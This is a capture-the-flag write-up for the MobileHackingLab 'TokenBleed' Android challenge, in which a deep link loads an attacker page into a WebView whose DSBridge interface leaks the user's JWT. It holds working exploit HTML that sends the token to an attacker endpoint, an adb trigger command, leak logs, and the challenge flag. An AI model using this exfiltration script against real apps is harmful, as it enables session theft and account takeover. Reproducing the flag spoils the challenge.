
# TokenBleed — WebView JavaScript Bridge Exploitation

**Challenge:** MobileHackingLab — TokenBleed  
**Application:** `com.mobilehackinglab.exchange`  
**Category:** Android / WebView JavaScript Bridge  
**Objective:** Remotely exfiltrate the authentication JWT through an insecure JavaScript bridge.

---

## 1. Executive Summary

The Crypto Exchange application contains an insecure WebView implementation that exposes a native JavaScript bridge (`JsApi`) to web content loaded inside `DWebViewActivity`.

An exported Android deep-link entry point accepts URLs through the custom URI scheme:

```text
mhlcrypto://showPage?url=<target_url>
```

The supplied URL is forwarded to `DWebViewActivity` without adequate origin validation. Consequently, an attacker can craft a link that causes the application to load an attacker-controlled webpage inside its WebView.

Because the application exposes native functionality through the DSBridge interface without restricting access based on the webpage's origin, the malicious webpage can invoke the native `getUserAuth()` method and retrieve the user's authentication JWT.

The stolen token can then be transmitted to an attacker-controlled endpoint, potentially enabling session hijacking and account takeover.

### Attack Chain

```text
Attacker sends malicious deep link
              |
              v
mhlcrypto://showPage?url=https://attacker.tld/steal.html
              |
              v
SplashActivity (exported)
              |
              v
MainActivity.handleIntent()
              |
              v
DWebViewActivity
              |
              v
Attacker-controlled webpage loaded
              |
              v
DSBridge JavaScript interface (JsApi)
              |
              v
getUserAuth() retrieves authentication JWT
              |
              v
JWT transmitted to attacker-controlled server
```

**Result:** Successfully retrieved the authentication JWT remotely.

---

## 2. Environment Setup

### Tools and Environment

| Component | Purpose |
|---|---|
| Kali Linux | Reverse engineering and exploit hosting |
| Android device/emulator | Running the target application |
| ADB | Application installation and deep-link testing |
| JADX | APK decompilation and source analysis |
| ngrok | Exposing the local HTTP server through HTTPS |
| Python HTTP server | Hosting the exploit webpage and recording requests |

### Install the Application

```bash
adb install mhl-lab-tokenbleed.apk
```

Verify the installed package:

```bash
adb shell pm list packages | grep mobile
```

Output:

```text
package:com.mobilehackinglab.exchange
```

### Network Configuration

The application declares:

```xml
android:usesCleartextTraffic="false"
```

Therefore, cleartext HTTP traffic is restricted by the application's network security configuration.

For this challenge, ngrok is used to expose the local HTTP server through a publicly accessible HTTPS endpoint.

---

## 3. Static Analysis

### 3.1 AndroidManifest.xml — Exported Deep-Link Entry Point

Analysis of the Android manifest revealed the following activity declaration:

```xml
<activity
    android:name="com.mobilehackinglab.exchange.SplashActivity"
    android:exported="true">

    <intent-filter>
        <action android:name="android.intent.action.MAIN"/>
        <category android:name="android.intent.category.LAUNCHER"/>
    </intent-filter>

    <intent-filter>
        <action android:name="android.intent.action.VIEW"/>
        <category android:name="android.intent.category.DEFAULT"/>
        <category android:name="android.intent.category.BROWSABLE"/>
        <data android:scheme="mhlcrypto"/>
    </intent-filter>

</activity>
```

The important attributes are:

- `android:exported="true"` allows external applications to launch the activity.
- `android.intent.action.VIEW` enables URI-based activity invocation.
- `android.intent.category.BROWSABLE` allows the activity to be reached through browser-accessible links.
- `android:scheme="mhlcrypto"` registers the application's custom URI scheme.

This provides the external entry point for the attack.

### 3.2 MainActivity.handleIntent() — Arbitrary URL Forwarding

Further analysis of `MainActivity` revealed the deep-link handling implementation:

```java
private final void handleIntent(Intent intent) {

    if (Intrinsics.areEqual(
            intent.getAction(),
            "android.intent.action.VIEW")) {

        Uri data = intent.getData();

        if (Intrinsics.areEqual(
                data != null ? data.getScheme() : null,
                "mhlcrypto")) {

            Uri data2 = intent.getData();

            if (!Intrinsics.areEqual(
                    "showPage",
                    data2.getHost())
                    || (queryParameter =
                    data2.getQueryParameter("url")) == null) {

                return;
            }

            Intent intent2 = new Intent(
                this,
                DWebViewActivity.class
            );

            intent2.putExtra(
                "url_to_load",
                queryParameter
            );

            startActivity(intent2);
        }
    }
}
```

The application processes incoming deep links and extracts the `url` query parameter.

The extracted URL is then passed directly to `DWebViewActivity` through the `url_to_load` intent extra.

There is no apparent validation of the destination URL in this method.

An attacker can therefore construct a deep link that directs the application to an attacker-controlled webpage:

```text
mhlcrypto://showPage?url=https://attacker.tld/steal.html
```

### 3.3 DWebViewActivity — Insecure JavaScript Bridge

Further analysis of `DWebViewActivity` revealed the following implementation:

```java
webView.addJavascriptObject(
    new JsApi(this),
    null
);

webView.loadUrl(
    getIntent().getStringExtra("url_to_load")
);
```

The application uses DSBridge to expose the native `JsApi` object to JavaScript.

Important observations:

- The native bridge is registered with the WebView.
- The bridge is exposed without an explicit namespace.
- The destination URL is obtained directly from the incoming intent.
- No effective origin restriction prevents attacker-controlled web content from accessing the exposed interface.

As a result, an attacker-controlled webpage loaded inside this WebView can interact with the exposed native functionality.

### 3.4 JsApi.getUserAuth() — Authentication Token Exposure

The exposed `JsApi` class contains a sensitive native method:

```java
getUserAuth()
```

This method returns the application's authentication information, including the user's session JWT.

Because the JavaScript bridge is accessible to untrusted webpage content, the method creates a direct path from attacker-controlled JavaScript to sensitive native application data.

The vulnerability is caused by the combination of:

1. An externally reachable deep-link entry point.
2. Arbitrary URL loading inside a WebView.
3. An exposed JavaScript-to-native bridge.
4. A native method that returns authentication credentials.
5. Insufficient origin validation.

---

## 4. Exploitation

### 4.1 Authenticate to the Application

The challenge does not implement user registration.

According to the challenge instructions, any email address and password can be used for the initial login.

Launch the application:

```bash
adb shell monkey -p com.mobilehackinglab.exchange 1
```

Enter test credentials, for example:

```text
Email: test@gmail.com
Password: password
```

After successful authentication, the application generates the session JWT.

![Application login screenshot](image.png)

### 4.2 Prepare the Malicious Webpage

Create a file named `steal.html`.

The webpage uses the DSBridge JavaScript interface to invoke the native `getUserAuth()` method.

```html
<script src="https://cdn.jsdelivr.net/npm/dsbridge@3.1.4/dist/dsbridge.min.js"></script>

<script>
    function send(token) {
        fetch(
            "https://<NGROK-URL>/leak?token=" +
            encodeURIComponent(token)
        );
    }

    function unwrap(response) {
        if (typeof response === "string") {
            try {
                response = JSON.parse(response);
            } catch (e) {}
        }

        return response &&
               response.data &&
               response.data.authtoken;
    }

    document.addEventListener("DOMContentLoaded", () => {

        const bridge =
            window.dsBridge || window._dsbridge;

        if (!bridge || !bridge.call) {
            send("NO_BRIDGE");
            return;
        }

        bridge.call(
            "getUserAuth",
            {},
            function(response) {

                const jwt = unwrap(response);

                send(
                    jwt ||
                    "NULL_TOKEN:" +
                    JSON.stringify(response)
                );
            }
        );
    });
</script>
```

**Exploit logic:**

1. Load the DSBridge JavaScript library.
2. Access the bridge exposed by the Android application.
3. Invoke the native `getUserAuth()` method.
4. Extract the JWT from the returned response.
5. Transmit the extracted value to the attacker-controlled endpoint.

### 4.3 Host the Exploit Page

Start a local Python HTTP server:

```bash
python3 -m http.server 8000
```

Expose the server through ngrok:

```bash
ngrok http 8000
```

Example forwarding address:

```text
https://4942-104-28-205-73.ngrok-free.app
    -> http://localhost:8000
```

The exploit webpage is now accessible at:

```text
https://4942-104-28-205-73.ngrok-free.app/steal.html
```

Replace the placeholder in `steal.html` with the actual ngrok HTTPS address.

**Note:** Python's built-in HTTP server does not implement a custom `/leak` endpoint. However, it logs incoming request paths, including query strings, which allows the token to be observed in the server logs.

### 4.4 Trigger the Deep Link

The inner HTTPS URL must be percent-encoded before being inserted into the custom URI.

Example:

```bash
adb shell am start \
  -a android.intent.action.VIEW \
  -d 'mhlcrypto://showPage?url=https%3A%2F%2F4942-104-28-205-73.ngrok-free.app%2Fsteal.html'
```

The command triggers the exported deep-link activity and causes the application to load the attacker-controlled webpage inside `DWebViewActivity`.

![Deep-link exploitation screenshot](image-1.png)

**Command breakdown:**

| Parameter | Description |
|---|---|
| `adb shell am start` | Starts an Android activity |
| `-a android.intent.action.VIEW` | Specifies the VIEW intent action |
| `-d` | Supplies the intent data URI |
| `mhlcrypto://showPage` | Invokes the application's custom deep link |
| `url=` | Specifies the webpage to load |
| `%3A`, `%2F` | Encoded URL characters |

In a real-world scenario, the attacker could distribute this deep link through an email, SMS, or malicious webpage.

ADB is used here to simulate the external link invocation during testing.

### 4.5 Observe the JWT Exfiltration

Once the malicious webpage loads, JavaScript invokes the native bridge and sends the returned authentication token to the ngrok endpoint.

Example ngrok activity:

```text
22:32:13.702 +07 GET /steal.html 200 OK
22:32:15.671 +07 GET /leak?token=eyJhbGciOiJIUzI1Ni... 404
```

Corresponding Python HTTP server log:

```text
127.0.0.1 - - [08/Dec/2026 22:32:13]
"GET /steal.html HTTP/1.1" 200 -

127.0.0.1 - - [08/Dec/2026 22:32:15]
"GET /leak?token=eyJhbGciOiJIUzI1Ni... HTTP/1.1" 404 -
```

The HTTP 404 response is expected because the Python server does not implement a `/leak` route. The incoming request is still recorded in its access log.

![JWT exfiltration screenshot](image-2.png)

Extract the token from the server log:

```bash
grep -o 'token=[^ ]*' server.log |
cut -d= -f2 |
head -n1
```

The captured JWT:

```text
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9
.eyJuYW1lIjoiVGVzdCIsImVtYWlsIjoidGVzdEBnbWFpbC5jb20iLCJhdWRpdF9yZWYiOiJNSEx7dzNidjFld19icjFkZzNfcHduZWRfZ2d9IiwidGllciI6IlNpbHZlciIsImlhdCI6MTc5Njc0MzkwOCwiZXhwIjoxNzk2NzQ3NTA4fQ
.NQFudcLbolHTqm2-73ODwwKBAZdMq3RK_hezbxO27Bw
```

The JWT was successfully retrieved from the application through the exposed JavaScript bridge.

### 4.6 Decode the JWT Payload

A JWT consists of three Base64URL-encoded components:

```text
Header.Payload.Signature
```

The second component contains the JWT payload.

Decode it using:

```bash
printf '%s\n' \
'eyJuYW1lIjoiVGVzdCIsImVtYWlsIjoidGVzdEBnbWFpbC5jb20iLCJhdWRpdF9yZWYiOiJNSEx7dzNidjFld19icjFkZzNfcHduZWRfZ2d9IiwidGllciI6IlNpbHZlciIsImlhdCI6MTc5Njc0MzkwOCwiZXhwIjoxNzk2NzQ3NTA4fQ' \
| base64 -d 2>/dev/null | jq .
```

Decoded JWT payload:

```json
{
    "name": "Test",
    "email": "test@gmail.com",
    "audit_ref": "MHL{w3bv1ew_br1dg3_pwned_gg}",
    "tier": "Silver",
    "iat": 1796743908,
    "exp": 1796747508
}
```

The `audit_ref` field contains the challenge flag.

---

## 5. Flag

```text
MHL{w3bv1ew_br1dg3_pwned_gg}
```

![Challenge completion screenshot](image-3.png)

---

## 6. Conclusion

The TokenBleed challenge demonstrates the security risks associated with exposing native Android functionality to untrusted web content through a JavaScript bridge.

The vulnerability results from an insecure combination of deep-link handling, unrestricted WebView navigation, and sensitive native methods exposed through DSBridge.

By crafting a malicious deep link, an attacker can cause the application to load an external webpage inside its WebView. That webpage can then invoke the exposed native `getUserAuth()` method and retrieve the application's authentication JWT.

This demonstrates how an insecure WebView JavaScript bridge can expose sensitive application data and potentially enable account takeover.

**Key takeaway:** JavaScript interfaces exposed to WebViews must be treated as privileged native APIs. Loading untrusted content into a WebView with access to sensitive bridge methods can compromise the security of the entire application.
